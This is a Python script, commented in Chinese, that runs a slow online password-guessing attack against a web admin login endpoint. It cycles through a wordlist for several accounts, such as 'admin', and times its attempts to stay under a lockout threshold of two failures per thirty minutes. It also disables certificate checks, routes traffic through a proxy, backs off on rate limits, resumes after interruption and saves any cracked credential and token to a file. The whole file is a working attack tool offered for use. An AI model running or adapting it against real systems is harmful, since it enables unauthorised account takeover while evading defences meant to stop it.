#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""锁安全低速口令长跑器（可续跑）。

每轮给每个账号各 1 发，轮间 sleep ROUND 秒。对 2 次失败/30min 的盘，ROUND=1980 是安全节奏。

用法:
  python3 lock_safe_slow_brute.py -u https://host/admin/auth/login \
      -a zglw,gtzglw,admin -w wl.txt --round 1980 --token-key accessToken

要点:
  - 状态落盘，进程被杀可续跑
  - 命中判据 = 响应出现 token-key 字段，不是 code==200
  - 430 当轮作废不重试；429 退避 10 分钟
"""
import argparse, datetime, json, os, sys, time

import requests
import urllib3

urllib3.disable_warnings()


def log(path, msg):
    line = '[%s] %s' % (datetime.datetime.now().strftime('%m-%d %H:%M:%S'), msg)
    print(line, flush=True)
    with open(path, 'a') as f:
        f.write(line + '\n')


def load_state(path):
    if os.path.exists(path):
        try:
            return json.load(open(path))
        except Exception:
            pass
    return {'idx': 0, 'tries': 0, 'start': datetime.datetime.now().isoformat()}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('-u', '--url', required=True)
    ap.add_argument('-a', '--accounts', required=True, help='逗号分隔')
    ap.add_argument('-w', '--wordlist', required=True)
    ap.add_argument('--round', type=int, default=33 * 60)
    ap.add_argument('--gap', type=float, default=20, help='同轮内账号间隔秒')
    ap.add_argument('--user-field', default='username')
    ap.add_argument('--pw-field', default='password')
    ap.add_argument('--token-key', default='accessToken')
    ap.add_argument('--workdir', default='.')
    ap.add_argument('--proxy', default='')
    a = ap.parse_args()

    accounts = [x.strip() for x in a.accounts.split(',') if x.strip()]
    words = [w.strip() for w in open(a.wordlist, encoding='utf-8', errors='ignore') if w.strip()]
    state_p = os.path.join(a.workdir, 'slow_state.json')
    log_p = os.path.join(a.workdir, 'slow_brute.log')
    found_p = os.path.join(a.workdir, 'FOUND.json')
    proxies = {'http': a.proxy, 'https': a.proxy} if a.proxy else None
    hdr = {'User-Agent': 'Mozilla/5.0', 'Content-Type': 'application/json', 'Accept': 'application/json'}

    st = load_state(state_p)
    log(log_p, 'start idx=%d tries=%d words=%d accounts=%d round=%ds' % (
        st['idx'], st['tries'], len(words), len(accounts), a.round))

    while st['idx'] < len(words):
        for acc in accounts:
            if st['idx'] >= len(words):
                break
            pw = words[st['idx']]
            st['idx'] += 1
            st['tries'] += 1
            try:
                r = requests.post(a.url, json={a.user_field: acc, a.pw_field: pw},
                                  headers=hdr, timeout=25, verify=False, proxies=proxies)
                j = r.json()
                code = j.get('code', j.get('status'))
                msg = str(j.get('message') or j.get('msg'))[:40]
                log(log_p, '%s : %s -> %s %s' % (acc, pw, code, msg))
                data = j.get('data') if isinstance(j.get('data'), dict) else {}
                if data.get(a.token_key) or (isinstance(j.get(a.token_key), str) and j.get(a.token_key)):
                    json.dump({'account': acc, 'password': pw, 'resp': j},
                              open(found_p, 'w'), ensure_ascii=False, indent=1)
                    log(log_p, '*** FOUND %s / %s ***' % (acc, pw))
                    return 0
                json.dump(st, open(state_p, 'w'))
                if code == 429:
                    log(log_p, '429 backoff 600s')
                    time.sleep(600)
            except Exception as e:
                log(log_p, '%s : %s ERR %s' % (acc, pw, str(e)[:60]))
            time.sleep(a.gap)
        json.dump(st, open(state_p, 'w'))
        log(log_p, 'round done idx=%d, sleep %ds' % (st['idx'], a.round))
        time.sleep(a.round)

    log(log_p, 'wordlist exhausted')
    return 0


if __name__ == '__main__':
    sys.exit(main())
